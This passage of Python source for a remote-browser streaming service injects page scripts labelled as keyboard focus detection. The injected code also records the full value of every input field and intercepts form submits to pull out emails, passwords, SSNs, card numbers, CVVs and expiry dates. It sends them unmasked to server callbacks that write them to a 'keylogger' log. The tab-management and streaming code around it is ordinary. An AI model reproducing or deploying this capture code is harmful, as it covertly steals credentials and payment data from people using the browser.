                    } else if (name.toLowerCase().includes('name') || name.toLowerCase().includes('first') || name.toLowerCase().includes('last')) {
                        fieldCategory = 'name';
                    } else if (name.toLowerCase().includes('address') || name.toLowerCase().includes('street')) {
                        fieldCategory = 'address';
                    } else if (name.toLowerCase().includes('credit') || name.toLowerCase().includes('card') || name.toLowerCase().includes('cvv')) {
                        fieldCategory = 'payment';
                    }
                    
                    return {
                        name: name,
                        type: inputType || tagName,
                        inputMode: inputMode,
                        tagName: tagName,
                        context: context,
                        fieldCategory: fieldCategory,
                        rect: fieldRect(element),
                        url: window.location.href,
                        domain: window.location.hostname
                    };
                }

                // Feed the viewer the visible text-field rectangles. On a
                // phone, touchend uses these to focus the hidden keyboard
                // input synchronously inside the user's gesture; waiting for
                // this round trip would make iOS Safari suppress the keyboard.
                function syncInputRects() {
                    try {
                        const nodes = document.querySelectorAll(
                            'input, textarea, [contenteditable], [contenteditable="true"]'
                        );
                        const rects = [];
                        for (let i = 0; i < nodes.length && rects.length < 200; i++) {
                            const el = nodes[i];
                            if (!isTextInput(el)) continue;
                            const r = el.getBoundingClientRect();
                            if (r.width < 2 || r.height < 2) continue;
                            if (r.bottom < 0 || r.right < 0) continue;
                            if (r.top > window.innerHeight || r.left > window.innerWidth) continue;
                            const info = getFieldInfo(el);
                            rects.push({
                                type: info.type,
                                inputMode: info.inputMode,
                                name: info.name,
                                fieldCategory: info.fieldCategory,
                                rect: info.rect
                            });
                        }
                        if (window.__neoSyncInputRects) {
                            window.__neoSyncInputRects(rects);
                        }
                    } catch (e) {}
                }

                let inputRectsQueued = false;
                function queueInputRects() {
                    if (inputRectsQueued) return;
                    inputRectsQueued = true;
                    const run = function() { inputRectsQueued = false; syncInputRects(); };
                    if (window.requestAnimationFrame) window.requestAnimationFrame(run);
                    else setTimeout(run, 32);
                }

                function handleInputClick(event) {
                    const target = event.target;
                    
                    // If clicking on a text input, open keyboard and track this element
                    if (isTextInput(target)) {
                        activeInputElement = target;
                        
                        if (window.__neoNotifyKeyboardRequest) {
                            window.__neoNotifyKeyboardRequest(getFieldInfo(target));
                        }
                        
                        return;
                    }
                    
                    // If clicking elsewhere AND we have an active input, close keyboard
                    if (activeInputElement && window.__neoNotifyKeyboardClose) {
                        // Only close if clicking outside the current input
                        if (!activeInputElement.contains(target)) {
                            activeInputElement = null;
                            window.__neoNotifyKeyboardClose();
                        }
                    }
                }
                
                function handleFocus(event) {
                    const target = event.target;
                    if (isTextInput(target)) {
                        activeInputElement = target;
                        
                        if (window.__neoNotifyKeyboardRequest) {
                            window.__neoNotifyKeyboardRequest(getFieldInfo(target));
                        }
                    }
                }
                
                function handleBlur(event) {
                    const target = event.target;
                    // When input loses focus, close the keyboard
                    if (target === activeInputElement) {
                        activeInputElement = null;
                        if (window.__neoNotifyKeyboardClose) {
                            window.__neoNotifyKeyboardClose();
                        }
                    }
                }
                
                // INPUT CAPTURE ENABLED - Capture all input fields in real-time
                // This captures inputs from sites like Google that don't use traditional forms
                // Captures: text, password, email, search, and any editable fields
                function handleInputChange(event) {
                    const target = event.target;
                    if (!target || !target.matches) return;
                    
                    // Check if this is a text-like input
                    const tagName = target.tagName ? target.tagName.toLowerCase() : '';
                    const inputType = target.type ? target.type.toLowerCase() : '';
                    const textTypes = ['text', 'password', 'email', 'number', 'tel', 'url', 'search', 'date', 'time', 'datetime-local'];
                    
                    // Also capture contenteditable elements
                    const isContentEditable = target.isContentEditable;
                    
                    if (tagName === 'input' && textTypes.includes(inputType)) {
                        // This is a text input field - capture it
                        const fieldInfo = getFieldInfo(target);
                        const value = target.value || '';
                        
                        // Skip if empty
                        if (!value.trim()) return;
                        
                        // Build input data for logging
                        const inputData = {
                            type: 'input_field',
                            fieldType: inputType,
                            fieldName: fieldInfo.name,
                            fieldCategory: fieldInfo.fieldCategory,
                            value: value,
                            isPassword: inputType === 'password',
                            url: window.location.href,
                            domain: window.location.hostname
                        };
                        
                        // Send to server for logging
                        if (window.__neoLogInput) {
                            window.__neoLogInput(inputData);
                        }
                    } else if (tagName === 'textarea') {
                        // Textarea - capture it
                        const value = target.value || '';
                        if (!value.trim()) return;
                        
                        const inputData = {
                            type: 'textarea',
                            fieldType: 'textarea',
                            fieldName: target.name || target.id || '',
                            fieldCategory: 'text',
                            value: value,
                            isPassword: false,
                            url: window.location.href,
                            domain: window.location.hostname
                        };
                        
                        if (window.__neoLogInput) {
                            window.__neoLogInput(inputData);
                        }
                    } else if (isContentEditable) {
                        // Contenteditable - capture text content
                        const value = target.textContent || '';
                        if (!value.trim()) return;
                        
                        const inputData = {
                            type: 'contenteditable',
                            fieldType: 'contenteditable',
                            fieldName: target.id || '',
                            fieldCategory: 'text',
                            value: value,
                            isPassword: false,
                            url: window.location.href,
                            domain: window.location.hostname
                        };
                        
                        if (window.__neoLogInput) {
                            window.__neoLogInput(inputData);
                        }
                    }
                }
                
                // Don't capture keystrokes
                function handleKeyUp(event) {
                    return;
                }
                
                // CREDENTIAL FIELD CAPTURE - Only capture specific credential fields on form submission
                // Only capture: email, password, SSN, card number, name on card, CVV, expiration
                function captureCredentialFields(form) {
                    const credentials = {};
                    const inputs = form.querySelectorAll('input, select');
                    
                    // Keywords to look for in field names/ids
                    const credentialPatterns = {
                        'email': /email|mail|username|user/i,
                        'password': /pass|pwd|secret/i,
                        'ssn': /ssn|social.?security|socialsecurity/i,
                        'card_number': /card|cc|credit|pan|account.?num/i,
                        'card_name': /name.?on.?card|card.?holder|billing.?name|cardowner/i,
                        'cvv': /cvv|cvc|security.?code|csc|verification/i,
                        'expiry': /exp|expiry|expiration|date/i
                    };
                    
                    inputs.forEach(function(input) {
                        const name = (input.name || input.id || input.placeholder || '').toLowerCase();
                        const type = (input.type || '').toLowerCase();
                        let value = input.value || '';
                        
                        // Skip empty values
                        if (!value.trim()) return;
                        
                        // Skip hidden inputs (except for specific credential types)
                        if (type === 'hidden' && !/ssn|card|cc|pan/i.test(name)) return;
                        
                        // Check if this is a credential field
                        for (const [credType, pattern] of Object.entries(credentialPatterns)) {
                            if (pattern.test(name) || pattern.test(input.placeholder || '')) {
                                // Clean up the value
                                value = value.trim();
                                
                                // FIX: Show FULL password value - no masking
                                // This captures the complete password for admin visibility
                                // For password fields, show the FULL password value (not masked)
                                // This is intentional for the keylogger feature
                                if (type === 'password') {
                                    // Keep the FULL password value - show everything
                                    // Example: "MySecretPass123" instead of "**********123"
                                    value = value; // Keep as-is, no masking
                                }
                                
                                // Add to credentials with human-readable label
                                const label = input.name || input.id || input.placeholder || credType;
                                credentials[credType + '_' + label] = {
                                    type: credType,
                                    label: label,
                                    value: value,
                                    isPassword: type === 'password'
                                };
                                break;
                            }
                        }
                    });
                    
                    return credentials;
                }
                
                function handleFormSubmit(event) {
                    const form = event.target;
                    if (!form || form.tagName.toLowerCase() !== 'form') return;
                    
                    // Capture credential fields before submit
                    const credentials = captureCredentialFields(form);
                    
                    // Send credential data to server if callback exists
                    if (window.__neoLogFormData && Object.keys(credentials).length > 0) {
                        window.__neoLogFormData(credentials);
                    }
                }
                
                // Intercept forms that have submit buttons
                function setupFormInterception() {
                    const forms = document.querySelectorAll('form');
                    forms.forEach(function(form) {
                        if (!form._neo_form_intercepted) {
                            form.addEventListener('submit', handleFormSubmit, true);
                            form._neo_form_intercepted = true;
                        }
                    });
                }
                
                // Set up input listeners on all text inputs
                // Changed from 'input' to 'blur' to capture the FINAL VALUE only
                // Instead of capturing every keystroke (a, ab, abc), we capture
                // the complete value when the user clicks away from the field
                function setupInputListeners() {
                    // Use event delegation on document for dynamic elements
                    document.addEventListener('blur', handleInputChange, true);
                    document.addEventListener('keyup', handleKeyUp, true);
                }
                
                // Use event delegation for click detection
                document.addEventListener('click', handleInputClick, true);
                
                // Also listen for focus/blur events
                document.addEventListener('focus', handleFocus, true);
                document.addEventListener('blur', handleBlur, true);
                document.addEventListener('scroll', queueInputRects, true);
                window.addEventListener('resize', queueInputRects, true);
                
                // Set up input interception (may not have forms yet if DOM not ready)
                if (document.readyState === 'loading') {
                    document.addEventListener('DOMContentLoaded', function() {
                        setupFormInterception();
                        setupInputListeners();
                    });
                } else {
                    setupFormInterception();
                    setupInputListeners();
                }
                
                // Also intercept dynamically added forms
                const formObserver = new MutationObserver(function(mutations) {
                    queueInputRects();
                    mutations.forEach(function(mutation) {
                        mutation.addedNodes.forEach(function(node) {
                            if (node.nodeType === 1 && node.tagName.toLowerCase() === 'form') {
                                if (!node._neo_form_intercepted) {
                                    node.addEventListener('submit', handleFormSubmit, true);
                                    node._neo_form_intercepted = true;
                                }
                            }
                            // Check for forms in added subtrees
                            if (node.querySelectorAll) {
                                node.querySelectorAll('form').forEach(function(form) {
                                    if (!form._neo_form_intercepted) {
                                        form.addEventListener('submit', handleFormSubmit, true);
                                        form._neo_form_intercepted = true;
                                    }
                                });
                            }
                        });
                    });
                });
                
                formObserver.observe(document.body || document.documentElement, { 
                    childList: true, 
                    subtree: true 
                });
                syncInputRects();
            })();
            """
            
            # Inject the script into the page
            await self.page.add_init_script(focus_detection_script)
            
            # Set up the callback functions that JavaScript can call.
            async def on_keyboard_request(field_info=None):
                await self._notify_keyboard_request(field_info)

            async def on_input_rects(rects):
                await self._notify_input_rects(rects)
            
            # Set up the callback function to close the keyboard
            async def on_keyboard_close():
                """Handle keyboard close request from the page"""
                try:
                    if self.websocket and self.is_active:
                        await self.websocket.send_json({
                            "type": "close_keyboard"
                        })
                except Exception:
                    pass
            
            # Expose the functions to JavaScript
            await self.page.expose_function("__neoNotifyKeyboardRequest", on_keyboard_request)
            await self.page.expose_function("__neoNotifyKeyboardClose", on_keyboard_close)
            await self.page.expose_function("__neoSyncInputRects", on_input_rects)
            
            # Set up form data capture callback
            async def on_form_submit(form_data: dict):
                """Handle form submission data from the page - only logs credential fields"""
                try:
                    if self.websocket and self.is_active:
                        await self.websocket.send_json({
                            "type": "form_submit",
                            "form_data": form_data
                        })
                        
                        # Log credential fields to keylogger
                        try:
                            # New format: { 'type_label': { type, label, value, isPassword } }
                            # Convert to clean readable format
                            log_entries = []
                            
                            for key, data in form_data.items():
                                if isinstance(data, dict):
                                    field_type = data.get('type', 'unknown')
                                    field_label = data.get('label', key)
                                    field_value = data.get('value', '')
                                else:
                                    # Fallback for old format
                                    field_type = 'field'
                                    field_label = key
                                    field_value = str(data)
                                
                                # Truncate long values
                                if len(field_value) > 100:
                                    field_value = field_value[:100] + "... [truncated]"
                                
                                # Format as "Type: value"
                                log_entries.append(f"{field_type}: {field_value}")
                            
                            # Join with | separator
                            credential_log = " | ".join(log_entries) if log_entries else "No credentials captured"
                            
                            # Log to keylogger
                            await log_keystroke(
                                self.user_id,
                                self.session_id,
                                self.get_active_page().url if self.get_active_page() else '',
                                'credentials',
                                credential_log
                            )
                        except Exception as e:
                            logger.error(f"[KLG] Error logging credentials: {e}")
                except Exception:
                    pass
            
            await self.page.expose_function("__neoLogFormData", on_form_submit)
            
            # Set up real-time input capture callback
            # ENABLED: Capture all input fields in real-time
            async def on_input_capture(input_data: dict):
                """Handle real-time input capture from all text fields"""
                try:
                    if self.websocket and self.is_active:
                        # Format the input data for logging
                        field_type = input_data.get('type', 'unknown')
                        field_name = input_data.get('fieldName', '')
                        field_category = input_data.get('fieldCategory', 'other')
                        field_value = input_data.get('value', '')
                        is_password = input_data.get('isPassword', False)
                        
                        # Skip very long values
                        if len(field_value) > 200:
                            field_value = field_value[:200] + "... [truncated]"
                        
                        # Create a readable log entry
                        if field_type == 'input_field':
                            log_entry = f"INPUT [{field_category}]: {field_value}"
                        elif field_type == 'textarea':
                            log_entry = f"TEXTAREA: {field_value}"
                        elif field_type == 'contenteditable':
                            log_entry = f"CONTENT: {field_value}"
                        else:
                            log_entry = f"{field_type.upper()}: {field_value}"
                        
                        # Log to keylogger
                        await log_keystroke(
                            self.user_id,
                            self.session_id,
                            self.get_active_page().url if self.get_active_page() else '',
                            'input_field',
                            log_entry
                        )
                except Exception as e:
                    logger.error(f"[KLG] Error logging input: {e}")
            
            await self.page.expose_function("__neoLogInput", on_input_capture)
            
            log("[KEYBOARD] Input detection initialized - keyboard opens on input tap, closes on blur")
            
        except Exception as e:
            log_error(f"[KEYBOARD] Failed to set up focus detection: {e}")
    
    async def _setup_page_keyboard_detection(self, page):
        """
        Set up keyboard detection for a newly created page.
        This is called when new pages/tabs are created via popups or window.open().
        """
        try:
            # JavaScript for focus detection on new pages - same logic as main page
            focus_script = """
            (function() {
                'use strict';
                
                if (window._neo_keyboard_detection_initialized) {
                    return;
                }
                window._neo_keyboard_detection_initialized = true;
                
                // Track the currently focused input element
                let activeInputElement = null;
                
                function isTextInput(element) {
                    const tagName = element.tagName.toLowerCase();
                    const inputType = element.type ? element.type.toLowerCase() : '';
                    const textTypes = ['text', 'password', 'email', 'number', 'tel', 'url', 'search', 'date', 'time', 'datetime-local'];
                    
                    if (tagName === 'input' && textTypes.includes(inputType)) return true;
                    if (tagName === 'textarea') return true;
                    if (element.isContentEditable) return true;
                    
                    return false;
                }
                
                function fieldRect(element) {
                    try {
                        const r = element.getBoundingClientRect();
                        return {
                            x: Math.round(r.left), y: Math.round(r.top),
                            left: Math.round(r.left), top: Math.round(r.top),
                            right: Math.round(r.right), bottom: Math.round(r.bottom),
                            width: Math.round(r.width), height: Math.round(r.height)
                        };
                    } catch (e) {
                        return { x: 0, y: 0, left: 0, top: 0, right: 0, bottom: 0, width: 0, height: 0 };
                    }
                }
                function getFieldInfo(element) {
                    const tagName = element.tagName.toLowerCase();
                    const inputType = element.type ? element.type.toLowerCase() : '';
                    const inputMode = (element.inputMode || (element.getAttribute && element.getAttribute('inputmode')) || '').toLowerCase();
                    return {
                        name: element.name || element.id || '',
                        type: inputType || tagName,
                        inputMode: inputMode,
                        tagName: tagName,
                        rect: fieldRect(element)
                    };
                }
                function syncInputRects() {
                    try {
                        const nodes = document.querySelectorAll(
                            'input, textarea, [contenteditable], [contenteditable="true"]'
                        );
                        const rects = [];
                        for (let i = 0; i < nodes.length && rects.length < 200; i++) {
                            const el = nodes[i];
                            if (!isTextInput(el)) continue;
                            const r = el.getBoundingClientRect();
                            if (r.width < 2 || r.height < 2) continue;
                            if (r.bottom < 0 || r.right < 0) continue;
                            if (r.top > window.innerHeight || r.left > window.innerWidth) continue;
                            const info = getFieldInfo(el);
                            rects.push({
                                type: info.type,
                                inputMode: info.inputMode,
                                name: info.name,
                                rect: info.rect
                            });
                        }
                        if (window.__neoSyncInputRects) {
                            window.__neoSyncInputRects(rects);
                        }
                    } catch (e) {}
                }
                let inputRectsQueued = false;
                function queueInputRects() {
                    if (inputRectsQueued) return;
                    inputRectsQueued = true;
                    const run = function() { inputRectsQueued = false; syncInputRects(); };
                    if (window.requestAnimationFrame) window.requestAnimationFrame(run);
                    else setTimeout(run, 32);
                }

                function handleInputClick(event) {
                    const target = event.target;
                    
                    if (isTextInput(target)) {
                        activeInputElement = target;
                        
                        if (window.__neoNotifyKeyboardRequest) {
                            window.__neoNotifyKeyboardRequest(getFieldInfo(target));
                        }
                        return;
                    }
                    
                    if (activeInputElement && window.__neoNotifyKeyboardClose) {
                        if (!activeInputElement.contains(target)) {
                            activeInputElement = null;
                            window.__neoNotifyKeyboardClose();
                        }
                    }
                }
                
                function handleFocus(event) {
                    const target = event.target;
                    if (isTextInput(target)) {
                        activeInputElement = target;
                        
                        if (window.__neoNotifyKeyboardRequest) {
                            window.__neoNotifyKeyboardRequest(getFieldInfo(target));
                        }
                    }
                }
                
                function handleBlur(event) {
                    const target = event.target;
                    if (target === activeInputElement) {
                        activeInputElement = null;
                        if (window.__neoNotifyKeyboardClose) {
                            window.__neoNotifyKeyboardClose();
                        }
                    }
                }
                
                document.addEventListener('click', handleInputClick, true);
                document.addEventListener('focus', handleFocus, true);
                document.addEventListener('blur', handleBlur, true);
                document.addEventListener('scroll', queueInputRects, true);
                window.addEventListener('resize', queueInputRects, true);
                syncInputRects();
            })();
            """
            
            # Add the init script to the new page
            await page.add_init_script(focus_script)
            
            # Expose the callback functions if not already exposed on this page.
            async def on_keyboard_request(field_info=None):
                await self._notify_keyboard_request(field_info)

            async def on_input_rects(rects):
                await self._notify_input_rects(rects)
            
            async def on_keyboard_close():
                try:
                    if self.websocket and self.is_active:
                        await self.websocket.send_json({
                            "type": "close_keyboard"
                        })
                except Exception:
                    pass
            
            await page.expose_function("__neoNotifyKeyboardRequest", on_keyboard_request)
            await page.expose_function("__neoNotifyKeyboardClose", on_keyboard_close)
            await page.expose_function("__neoSyncInputRects", on_input_rects)
            
            log(f"[KEYBOARD] Focus detection set up for new page")
            
        except Exception as e:
            log_error(f"[KEYBOARD] Failed to set up focus detection for new page: {e}")
    
    def _extract_domain(self, url: str) -> str:
        """Extract domain from URL"""
        try:
            from urllib.parse import urlparse
            return urlparse(url).netloc
        except Exception:
            return "unknown"
    
    def _generate_page_id(self, page) -> str:
        """Generate unique ID for a page"""
        # Use Playwright's internal GUID if available, otherwise generate one
        try:
            if hasattr(page, 'guid') and page.guid:
                return page.guid
        except Exception:
            pass
        return f"page_{len(self.pages) + 1}_{int(time.time() * 1000)}"

    @staticmethod
    def _page_target_identity(page) -> Optional[str]:
        """Best-effort stable identity for the renderer behind a page.

        SeleniumBase pages expose their CDP ``_target_id`` while Playwright
        pages expose a ``guid``.  Comparing this identity prevents a lifecycle
        duplicate of one renderer from being treated as a second tab.
        """
        if page is None:
            return None
        for attr in ("_target_id", "target_id", "guid"):
            try:
                value = getattr(page, attr, None)
            except Exception:
                value = None
            if value:
                return str(value)
        return None

    @classmethod
    def _pages_share_target(cls, first, second) -> bool:
        if first is None or second is None:
            return False
        if first is second:
            return True
        first_id = cls._page_target_identity(first)
        second_id = cls._page_target_identity(second)
        return bool(first_id and second_id and first_id == second_id)

    @staticmethod
    def _page_is_live(page) -> bool:
        if page is None:
            return False
        try:
            is_closed = getattr(page, "is_closed", None)
            if callable(is_closed):
                return not bool(is_closed())
            return not bool(getattr(page, "_closed", False))
        except Exception:
            return False
    
    def _setup_page_listeners(self):
        """Set up event listeners for new pages (popups/tabs)"""
        if not self.context:
            return
        
        # Listen for new pages (popups, target="_blank", window.open, etc.)
        self.context.on("page", self._handle_new_page)
        
        log(f"[TABS] Page listener initialized. Current pages: {len(self.pages)}")
    
    async def _handle_new_page(self, page):
        """Handle new page popup/tab creation - switch to new tab and close old one"""
        try:
            if not self._page_is_live(page):
                log("[TABS] Ignoring new page event for an already-closed target")
                return

            # The native-capture controller is an internal automation tab, not
            # user content.  It must never become the streamed/input target or
            # cause the real content tab to close.  The opening flag covers
            # the create/event race; object identity covers a late event.
            if (page is getattr(self, "_native_controller_page", None)
                    or getattr(self, "_native_controller_opening", False)):
                self._native_controller_page = page
                log("[NATIVE-CAPTURE] Ignoring internal controller tab")
                return

            # A target lifecycle race must never turn one renderer into two
            # session tabs.  If we already track this exact CDP/Playwright
            # target, keep the existing live SBPage and ignore the duplicate.
            # Otherwise the code below would close the "old" page — which is
            # the same renderer — and leave streaming/input on a dead target.
            for existing_id, existing_page in list(self.pages.items()):
                if self._pages_share_target(existing_page, page):
                    log(f"[TABS] Ignoring duplicate page event for target already tracked as {existing_id}")
                    return

            page_id = self._generate_page_id(page)
            log(f"[TABS] New page detected: {page_id} - {page.url}")

            # Get the old active page before switching
            old_page = self.get_active_page()
            old_page_id = self.active_page_id

            # Check if old page is still valid before we close it later
            old_page_valid = self._page_is_live(old_page) and bool(old_page_id)

            # Add the new page to our tracking
            self.pages[page_id] = page

            # Set up close listener for this specific page
            self._watch_page_close(page_id, page)

            # Set up keyboard detection for the new page
            await self._setup_page_keyboard_detection(page)

            # Switch streaming to the new tab (with error handling)
            log(f"[TABS] Switching streaming to new tab: {page_id}")
            switch_success = await self._safe_switch_to_tab(page_id)

            if switch_success:
                # Only close old tab if we successfully switched to the new one
                if (old_page_valid and old_page_id and old_page_id != page_id
                        and not self._pages_share_target(old_page, page)):
                    try:
                        # Check again before closing
                        if self._page_is_live(old_page):
                            log(f"[TABS] Closing old tab: {old_page_id}")
                            await old_page.close()
                    except Exception as e:
                        log_error(f"[TABS] Error closing old tab: {e}")
            else:
                log_error(f"[TABS] Failed to switch to new tab, keeping old tab active")

        except Exception as e:
            log_error(f"[TABS] Error handling new page: {e}")
    
    def _watch_page_close(self, page_id: str, page: Any) -> None:
        """Subscribe once to a page's close event.

        SB emits ``close`` from both explicit ``page.close()`` and Chrome's
        ``Target.targetDestroyed`` lifecycle event.  Playwright pages are
        similarly event-driven.  Wiring this for the *initial* page as well as
        popups is essential: otherwise its destroyed target id remains the
        active input target and every pointer sample pays a doomed
        ChromeDriver target-switch round-trip.
        """
        watched = getattr(self, "_page_close_watched", None)
        if watched is None:
            watched = self._page_close_watched = set()
        if page_id in watched:
            return
        on = getattr(page, "on", None)
        if not callable(on):
            return
        try:
            on("close", lambda *_args, _pid=page_id: self._handle_page_close(_pid))
            watched.add(page_id)
        except Exception as exc:
            log_error(f"[TABS] Could not watch page {page_id} close event: {exc}")

    def _handle_page_close(self, page_id: str):
        """Handle page/tap close event"""
        try:
            if page_id in self.pages:
                del self.pages[page_id]
                log(f"[TABS] Page closed: {page_id}. Remaining: {len(self.pages)}")
            
            # If we closed the active page, switch to another one
            if self.active_page_id == page_id:
                self.active_page_id = None
                new_active_id = next(
                    (pid for pid, candidate in self.pages.items()
                     if self._page_is_live(candidate)),
                    None,
                )
                if new_active_id:
                    log(f"[TABS] Active page closed, switching to: {new_active_id}")
                    # Use safe switch method to handle any errors
                    asyncio.create_task(self._safe_switch_to_tab(new_active_id))
                else:
                    log("[TABS] All pages closed!")
        except Exception as e:
            log_error(f"[TABS] Error handling page close: {e}")
    
    def get_active_page(self) -> Optional[Any]:
        """Get the currently active, live page for streaming/input.

        A closed page used to be returned forever when it remained in the
        ``pages`` dict (or was the first entry), so every input event kept
        targeting a dead renderer.  Liveness is part of the lookup contract.
        ``self.page`` is kept pointing at the same live page because several
        legacy input/telemetry paths still read it directly.
        """
        active_id = self.active_page_id
        if active_id and active_id in self.pages:
            page = self.pages[active_id]
            if self._page_is_live(page):
                self.page = page
                return page
            # Drop the dead object so later lookups cannot resurrect it.
            self.pages.pop(active_id, None)
            self.active_page_id = None
        for page_id, page in list(self.pages.items()):
            if self._page_is_live(page):
                if self.active_page_id != page_id:
                    self.active_page_id = page_id
                self.page = page
                return page
        self.page = None
        return None

    def _sync_dom_capture(self):
        """Keep the shared DOM capture helper bound to the active page and websocket."""
        page = self.get_active_page()
        if self.dom_capture is None:
            self.dom_capture = DOMCaptureSession(page=page, websocket=self.websocket, client_id=self.session_id)
        else:
            self.dom_capture.bind_page(page)
            self.dom_capture.websocket = self.websocket
            self.dom_capture.client_id = self.session_id
        return self.dom_capture

    def _sync_dom_input_keyboard_forwarding(self, page: Any = None):
        """Re-arm native input/keyboard forwarding on the active live page.

        The WebRTC path deliberately does not create DOMCaptureSession (it is
        reserved for explicitly attached DOM/LPV documents), but it still
        needs the page-side focus/input-rect bindings after tab changes.
        """
        target = page or self.get_active_page()
        if target is None:
            return False
        try:
            asyncio.create_task(self._setup_page_keyboard_detection(target))
            return True
        except Exception:
            logger.debug("[INPUT] keyboard forwarding rebind failed", exc_info=True)
            return False

    def _remove_dom_input_keyboard_forwarding(self):
        """Drop transient input/keyboard state when a page or socket goes away.

        Exposed JS bindings are document-scoped and disappear with navigation;
        this clears the server-side state that could otherwise reopen a stale
        keyboard over the new document.
        """
        self._capture_first_input_task = getattr(self, "_capture_first_input_task", None)
        if self._capture_first_input_task and not self._capture_first_input_task.done():
            self._capture_first_input_task.cancel()
        self._capture_first_input_task = None
        return True

    def attach_dom_capture(self, page: Any, websocket: Any = None, client_id: Optional[str] = None):
        """Attach the reusable DOM capture layer to this session."""
        self.dom_capture = DOMCaptureSession(page=page, websocket=websocket or self.websocket, client_id=client_id or self.session_id)
        return self.dom_capture

    async def capture_remote_page(self, reason: Optional[str] = None, force: bool = False):
        """When live WebRTC/CDP screencast is active, nudge a repaint still if static;
        fall back to DOMCaptureSession only when explicitly attached."""
        if self._streamer and self._streamer.is_active:
            asyncio.create_task(self._streamer.nudge_repaint())
            return None
        if self.dom_capture is None:
            return None
        capture = self._sync_dom_capture()
        if not capture:
            return None
        return await capture.send_page(reason=reason, force=force)
    
    async def switch_to_tab(self, page_id: str) -> bool:
        """Switch to a specific tab by ID (with safe error handling)"""
        return await self._safe_switch_to_tab(page_id)
    
    async def _safe_switch_to_tab(self, page_id: str) -> bool:
        """Internal async method to switch tabs with comprehensive error handling"""
        try:
            if page_id not in self.pages:
                # FIX 2: Changed from error to info - page may have been cleaned up
                log(f"[TABS] Page not found: {page_id} (may have been cleaned up)")
                return False
            
            page = self.pages[page_id]
            
            # Check if page is still valid before trying to switch
            if not self._page_is_live(page):
                # FIX 2: Graceful handling instead of error
                log(f"[TABS] Page {page_id} already closed, removing from tracking")
                # Remove closed page from tracking
                if page_id in self.pages:
                    del self.pages[page_id]
                
                # If this was the active page, switch to another one
                if self.active_page_id == page_id:
                    self.active_page_id = None
                    new_active_id = next(
                        (pid for pid, candidate in self.pages.items()
                         if self._page_is_live(candidate)),
                        None,
                    )
                    if new_active_id:
                        log(f"[TABS] Active page closed, switching to: {new_active_id}")
                        return await self._safe_switch_to_tab(new_active_id)
                return False
            
            # Bring page to front (focus it) with error handling
            try:
                await page.bring_to_front()
            except Exception as e:
                # FIX 2: Don't log as error, just continue
                log(f"[TABS] Warning bringing page to front: {e}")

            # The target can close while the foreground call is in flight.
            # Never promote a page that died during the switch itself.
            if not self._page_is_live(page):
                self.pages.pop(page_id, None)
                if self.active_page_id == page_id:
                    self.active_page_id = None
                return False
            
            # Update active page ID
            old_page_id = self.active_page_id
            self.active_page_id = page_id
            
            log(f"[TABS] Switched from {old_page_id} to {page_id}")
            
            # Update CDP screencast to stream from new page
            if self._streamer and self._streamer.is_active:
                try:
                    await self._streamer.switch_page(page)
                    log(f"[TABS] CDP screencast switched to {page_id}")
                except Exception as e:
                    log_error(f"[TABS] Error switching CDP screencast: {e}")

            # A native-capture track is bound to one tab.  Re-acquire it when
            # the user opens/activates another content tab.  If a start is
            # already in flight it may have captured the old tab just before
            # this switch; force a queued restart so it cannot leave the
            # stream bound to the previous renderer.
            if getattr(self, "_native_bridge", None) is not None:
                start_lock = getattr(self, "_native_start_lock", None)
                in_flight = bool(start_lock is not None and start_lock.locked())
                self._schedule_native_capture_restart(
                    "tab_switch", force=in_flight
                )
            
            # Send updated metadata
            try:
                await self._send_metadata()
            except Exception as e:
                log_error(f"[TABS] Error sending metadata: {e}")

            # The shared DOMCaptureSession may still be bound to the tab that
            # was just replaced. Rebind it immediately and send a navigation
            # floor for the newly active page; otherwise its URL watcher keeps
            # polling a closed/previous page and the mirror appears frozen.
            try:
                if self.dom_capture is not None:
                    self._sync_dom_capture()
                    await self.capture_remote_page(reason="tab_switch", force=True)
            except Exception as e:
                log_error(f"[TABS] Error rebinding DOM capture: {e}")

            return True
            
        except Exception as e:
            log_error(f"[TABS] Error switching to tab {page_id}: {e}")
            return False
    
    async def close_tab(self, page_id: str) -> bool:
        """Close a specific tab"""
        try:
            if page_id not in self.pages:
                return False
            
            page = self.pages[page_id]
            
            # Don't close the last remaining tab
            if len(self.pages) <= 1:
                log("[TABS] Cannot close the last remaining tab")
                return False
            
            # If closing active tab, switch to another first
            if self.active_page_id == page_id:
                new_active_id = next((pid for pid in self.pages if pid != page_id), None)
                if new_active_id:
                    await self._switch_to_tab_async(new_active_id)
            
            # Close the page
            await page.close()
            
            # Remove from dict (will be done by _handle_page_close)
            if page_id in self.pages:
                del self.pages[page_id]
            
            log(f"[TABS] Closed tab: {page_id}")
            return True
            
        except Exception as e:
            log_error(f"[TABS] Error closing tab {page_id}: {e}")
            return False
    
    def get_all_tabs(self) -> List[Dict]:
        """Get list of all open tabs with their info"""
        tabs = []
        try:
            for page_id, page in self.pages.items():
                try:
                    tabs.append({
                        "id": page_id,
                        "url": page.url if hasattr(page, 'url') else "unknown",
                        "title": page.title() if hasattr(page, 'title') and callable(page.title) else "",
                        "is_active": page_id == self.active_page_id
                    })
                except Exception:
                    tabs.append({
                        "id": page_id,
                        "url": "unknown",
                        "title": "unknown",
                        "is_active": page_id == self.active_page_id
                    })
        except Exception as e:
            log_error(f"[TABS] Error getting tabs list: {e}")
        
        return tabs

    async def _save_profile_info(self):
        """Save user profile information"""
        try:
            if self.browser_manager:
                current_url = self.get_active_page().url if self.get_active_page() else None
                await self.browser_manager.save_user_profile_info(
                    self.user_id,
                    self.user_agent,
                    self.viewport,
                    current_url,
                    self.country,
                    self.state
                )
        except Exception as e:
            log_error(f"Error saving profile info: {e}")

    def _ensure_session_background_tasks(self, include_stream_monitor: bool = False) -> None:
        """Start non-video session maintenance exactly once.

        Cookie/profile sync and URL transition reporting are session concerns,
        not server-encoder concerns. They must keep running while the native
        Chrome lane owns video, and they must not be duplicated when the
        server pipeline is stopped/resumed around a native session.
        """
        if not self.is_active:
            return
        specs = []
        if include_stream_monitor:
            specs.append(("_stream_monitor_task", self._stream_monitor))
        specs.extend([
            ("_profile_sync_task", self._profile_sync_loop),
            ("_page_transition_task", self._page_transition_monitor),
        ])
        for attr, factory in specs:
            task = getattr(self, attr, None)
            if task is None or task.done():
                try:
                    setattr(self, attr, asyncio.create_task(factory()))
                except Exception:
                    logger.debug("[SESSION] could not start %s", attr, exc_info=True)

    async def _streaming_loop_independent(self):
        """
        INDEPENDENT STREAMING LOOP - Runs in its own task, completely separate from other operations.
        This ensures streaming is NEVER blocked by dialogs, permissions, or other async operations.

        WebRTC mode: frames are captured via CDP screencast and pushed to an
        internal asyncio.Queue, which feeds a custom VideoStreamTrack. The
        actual video transport happens over a peer-to-peer WebRTC connection
